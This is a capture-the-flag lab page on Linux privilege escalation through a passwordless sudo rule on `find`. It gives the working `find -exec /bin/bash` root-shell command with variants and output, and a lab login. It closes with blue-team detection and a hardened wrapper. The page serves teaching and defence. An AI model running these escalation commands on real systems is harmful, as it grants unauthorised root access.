# C03 · Station A — NOPASSWD on `find` (GTFOBins) · ★☆☆☆

> **Chapter:** [[Chapter-03-Overview]] · **Next:** [[C03-Station-B-Writable-Sudo-Script]]
> **Host:** `hollow-dmz-01` · **Foothold:** `labuser1 : password123` · **Goal:** read `/root/flag.txt`
> **Primitive:** `sudo /usr/bin/find … -exec /bin/bash \;` — `find`'s `-exec` runs any command, and sudo makes that command root.

The #1 sudo bug on CTF boxes and in real audits. If a user can sudo on a general-purpose tool that has a documented "sudo escape" on [GTFOBins](https://gtfobins.github.io/), the game ends in one command.

---

## 1. Mission brief

BlackReef intel: Hollow's ops team let an engineer run `find` as root "to help with log cleanup". Nobody updated the rule when the engineer left. You're the engineer now.

---

## 2. Recon

Log in as `labuser1`, then ask sudo what it'll let you do:

```bash
ssh labuser1@target-sudo        # password: password123
sudo -l
```

Expected:

```
Matching Defaults entries for labuser1 on target-sudo:
    env_reset, mail_badpass, secure_path=..., use_pty, env_keep+=LD_PRELOAD

User labuser1 may run the following commands on target-sudo:
    (ALL) NOPASSWD: /usr/bin/find
    ... (other rules for other stations)
```

Read the first rule line by line:

| Token | Meaning |
|---|---|
| `(ALL)` | Run as any target user. Default is root. |
| `NOPASSWD:` | No password prompt — you just call sudo and it works. |
| `/usr/bin/find` | The exact command. No argument restriction. |

**Any arguments**, as **root**, **no password**. That's the whole surface.

Confirm the binary is really what you think it is:

```bash
ls -l /usr/bin/find
file /usr/bin/find
```

A normal `find`, root-owned, not SUID. The SUID isn't needed — sudo supplies the privilege.

---

## 3. The flaw (one sentence)

`find` carries `-exec`, which runs an arbitrary command for each match — and `sudo /usr/bin/find` runs `find` as root, so the `-exec`'d command runs as root.

---

## 4. The exploit

One command:

```bash
sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;
```

What lands:

```
root@hollow-dmz-01:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
root@hollow-dmz-01:/tmp# cat /root/flag.txt
R2R{sud0_rules_rules_everything_around_me}
```

Flag by flag:

| Token | What it does |
|---|---|
| `sudo` | Transition to root (NOPASSWD, no prompt). |
| `/usr/bin/find` | Use the absolute path. Keeps sudoers-matching honest. |
| `/tmp` | The starting directory to search. Any readable path works. |
| `-maxdepth 0` | Match only the starting path itself; don't walk anything. This stops `find` from printing every file in `/tmp`. |
| `-exec /bin/bash \;` | For the one "match" (the starting path), run `/bin/bash`. |
| `\;` | **Not `;`**. The escape stops the shell from interpreting `;` as a command separator; `find` needs to see a literal semicolon to know where the `-exec` clause ends. |

`-maxdepth 0` is just one of many ways to force a single match. All of these work:

```bash
sudo find . -maxdepth 0 -exec /bin/bash \;
sudo find /etc/passwd -exec /bin/bash \;
sudo find / -name passwd -quit -exec /bin/bash \;
```

The point is: produce **any** match, and `-exec` runs your command.

**No `-p` needed.** Unlike SUID bash in Chapter 01, sudo already set `uid=euid=gid=egid=0` before invoking `find`, so the spawned bash inherits a fully-root identity — there's nothing for bash to "drop".

---

## 5. Why it works (the mechanic)

Three facts stack:

1. **`sudo` transitions to root cleanly.** When the policy says yes, sudo calls `setuid(0)` and `setgid(0)` before `execve`'ing the target. The target starts with real UID = effective UID = 0. No `-p` gymnastics required.
2. **`find`'s `-exec` is a general-purpose runner.** It's documented behaviour: for each match, `find` forks and `execve`'s the argv following `-exec` (ending in `\;` or `\+`). It inherits the parent's UID — root.
3. **Sudo does not inspect arguments.** Its policy match is "is `/usr/bin/find` an allowed command for labuser1?" It doesn't know (and couldn't know without a semantic parser for every tool on earth) that `-exec` reaches arbitrary code.

### Timeline

| Time | Who | What |
|-----:|-----|------|
| `T+0` | `labuser1` | `sudo /usr/bin/find /tmp -maxdepth 0 -exec /bin/bash \;` |
| `T+0` | sudo | Policy check passes. `setuid(0); setgid(0); execve("/usr/bin/find", argv, env)`. |
| `T+0` | `find` (root) | Single match on `/tmp`. Forks, execve's `/bin/bash`. |
| `T+0` | `bash` (root) | Interactive prompt. Reads `/root/flag.txt`. Done. |

---

## 6. Pitfalls

### 6a. `\;` vs `;`

```bash
sudo find /tmp -maxdepth 0 -exec /bin/bash ;      # wrong — shell eats the ;
# find: missing argument to `-exec'
```

The shell parses `;` as a command separator **before** `find` sees it. Escape it (`\;`) or quote it (`';'`) so `find` gets the literal semicolon that ends its `-exec` clause.

### 6b. `-exec cmd {} \;` vs `-exec cmd \;`

If you add `{}` to the `-exec` clause, `find` substitutes the matched path into `{}`. Harmless for our purposes, but if the "command" you're running is `bash` you don't need any argument at all.

### 6c. GTFOBins has dozens of these

Don't memorise a list; bookmark [GTFOBins](https://gtfobins.github.io/). The same pattern (`-exec`, `-c`, shell escape, `!shell`) exists for `awk`, `vim`, `less`, `nano`, `man`, `env`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb`, and many more. Any one of them in NOPASSWD = root.

### 6d. "But it's just `find`!"

That's the admin's mistake, not yours. The point of this chapter is that `find`, `awk`, `less`, `vim` etc. are **not** innocent system tools from a privilege-boundary point of view. They're general-purpose runtimes with documented shell escapes. Never grant sudo on any of them.

---

## 7. Blue team: detect

Enumerate every sudoers rule and flag GTFOBins binaries:

```bash
for b in find awk vim less nano man env sed perl python3 tar unzip ruby \
         gdb ftp mysql dpkg apt wget curl git tee tee xxd zip 7z; do
  grep -RHnE "NOPASSWD?:[[:space:]]*(.*/${b}([[:space:]]|$))" \
       /etc/sudoers /etc/sudoers.d/ 2>/dev/null
done
```

- `-R` recurses into `/etc/sudoers.d/`.
- `-H -n` prints the file and line of each hit.
- `-E` turns on extended regex so `|` works.
- The regex catches the binary name at the end of a word boundary so `/usr/bin/find`, `/bin/find`, and an unqualified `find` all match.

Any match is a finding — a sudo rule that gives a user any one of these tools gives them root.

Runtime: auditd on `execve` with `euid=0` and `comm` matching the GTFOBins list is a strong secondary signal. A `find` or `awk` as root under a user session is almost always wrong.

---

## 8. Blue team: fix

Immediate:

```bash
sudo rm /etc/sudoers.d/rtr-a-find
```

Structural:

- **Never grant sudo on a general-purpose tool.** Grant on a specific wrapper that does exactly one thing, with input validated and path hardcoded.
- Prefer **file capabilities** (`setcap cap_dac_read_search+ep /path/to/wrapper`) over sudo for narrowly-scoped privileges.
- If `find` really must be sudo'd for a legacy workflow, scope it harshly: require a specific starting path, and wrap it in a script that strips `-exec`, `-execdir`, `-fprintf`, `-delete`, `-fls` from the argv before invoking the real `find`.

Example hardened wrapper that still lets ops search for a filename:

```bash
#!/bin/bash
# /usr/local/sbin/safe-find.sh — only accepts a filename pattern.
set -euo pipefail
pattern=$1
[[ $pattern =~ ^[A-Za-z0-9._-]+$ ]] || { echo "bad input" >&2; exit 2; }
exec /usr/bin/find /var/log -name "$pattern"
```

Grant sudo on `/usr/local/sbin/safe-find.sh` instead. No `-exec` reachable.

---

## 9. What you learned

- **Sudo on a general-purpose tool is sudo on `/bin/bash`.** `find`, `awk`, `vim`, `less`, `nano`, `env`, `man`, `sed`, `perl`, `python3`, `tar`, `unzip`, `ruby`, `gdb`, and friends all have documented GTFOBins "Sudo" entries that reach code execution. Memorise the pattern, not the list — any tool with `-exec`, `-c`, a `!` escape, or a plugin loader is a candidate.
- **`sudo -l` is step zero on every box.** Before anything else, ask sudo what it'll let you do. On this box the answer is five independent root paths; on a real target it might be one.
- **Sudo's policy match is textual, not semantic.** Sudo cannot know that `find -exec` reaches code. Defenders need to know that for sudo.
- **The GTFOBins "Sudo" column is first because this is the #1 class.** HTB *Shrek*, *Lame*, *Nibbles*, THM *Linux PrivEsc*, and countless real engagements end on `sudo find -exec`. See [[SUID-Privesc-Reference]] for the related SUID pattern and [[Chapter-01-Overview]] for the SUID version of `find`.
- **The habit:** when you spot a GTFOBins binary in `sudo -l`, read the exact command spec first. If there's no argument restriction (or the restriction is cosmetic), the one-command exploit works as written. Otherwise, think about whether the restriction leaves a shell-escape reachable (hint: it almost always does).

---

> Next: [[C03-Station-B-Writable-Sudo-Script]] — the sudoers entry is locked down. The *script it runs* is not.
> Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]] · [[Glossary]]
